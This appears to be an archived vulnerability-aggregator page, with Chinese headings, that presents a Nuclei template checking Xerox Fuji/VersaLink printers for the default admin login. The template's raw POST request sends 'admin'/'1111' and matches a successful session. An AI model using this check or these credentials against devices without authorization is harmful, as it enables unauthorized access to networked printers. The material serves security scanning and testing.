---
title: 'xerox-default-login: Xerox Fuji/VersaLink - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xerox Fuji/VersaLink
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox-default-login.yaml
biupoc_url: https://poc.biu.life/ti/4APK-23S1goLTKrfprESRF2RzM3u_StH4oEHl50Qpm6ePyCn8S7Jlwk7W9hOwy4qdAon2uxLW-zLg-F-2H19ge5JiGKryG3vMw
references:
- https://pentest-tools.com/vulnerabilities-exploits/xerox-fuji-versalink-default-login_29056
- https://s4e.io/tools/xerox-fujiversalink-default-login-scanner
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/KB0028659
- https://www.support.xerox.com/en-us/article/KB0029017
- https://4it.com.au/kb/article/fuji-xerox-default-password/
- https://www.passwarden.com/help/use-cases/xerox-versalink-default-password
- https://x-digital.com/blog/a-guide-to-xerox-default-admin-passwords/
- https://www.support.xerox.com/en-us/article/KB0121925
- https://cloud.projectdiscovery.io/?template=xerox-default-login
---

# xerox-default-login: Xerox Fuji/VersaLink - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4APK-23S1goLTKrfprESRF2RzM3u_StH4oEHl50Qpm6ePyCn8S7Jlwk7W9hOwy4qdAon2uxLW-zLg-F-2H19ge5JiGKryG3vMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xerox Fuji/VersaLink
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

The default login credentials for Xerox Fuji/VersaLink devices were used to access the admin panel during setup, typically with “admin” as the username and a default password like “1111” or the device serial number.

## PoC

```yaml
id: xerox-default-login

info:
  name: Xerox Fuji/VersaLink - Default Login
  author: DhiyaneshDk
  severity: high
  description: |
    The default login credentials for Xerox Fuji/VersaLink devices were used to access the admin panel during setup, typically with “admin” as the username and a default password like “1111” or the device serial number.
  reference:
    - https://www.support.xerox.com/en-us/article/KB0136271
  metadata:
    verified: true
    max-request: 1
  tags: xerox,versalink,fuji,default-login,intrusive

variables:
  username: admin
  password: 1111

http:
  - raw:
      - |
        POST /LOGIN.cmd HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/home/index.html

        NAME={{base64(username)}}&PSW={{base64(password)}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"result":"0"'
          - '"errorCode":"0"'
        condition: and

      - type: word
        part: header
        words:
          - "ssid="

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100edce58800f6f2ce11bc50bbfe98183367821a26d8188d9f7caafc8ee7eaa464b022100d5b4a23ffe2062777471b913a4e8c7950a350ac4116e208e002dd6dad194a289:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_xerox-default-login-xerox-fuji-versalink-default-login.yaml`](../../pocs/2026/2026_xerox-default-login-xerox-fuji-versalink-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/xerox-fuji-versalink-default-login_29056
- https://s4e.io/tools/xerox-fujiversalink-default-login-scanner
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/KB0028659
- https://www.support.xerox.com/en-us/article/KB0029017
- https://4it.com.au/kb/article/fuji-xerox-default-password/
- https://www.passwarden.com/help/use-cases/xerox-versalink-default-password
- https://x-digital.com/blog/a-guide-to-xerox-default-admin-passwords/
- https://www.support.xerox.com/en-us/article/KB0121925
- https://cloud.projectdiscovery.io/?template=xerox-default-login
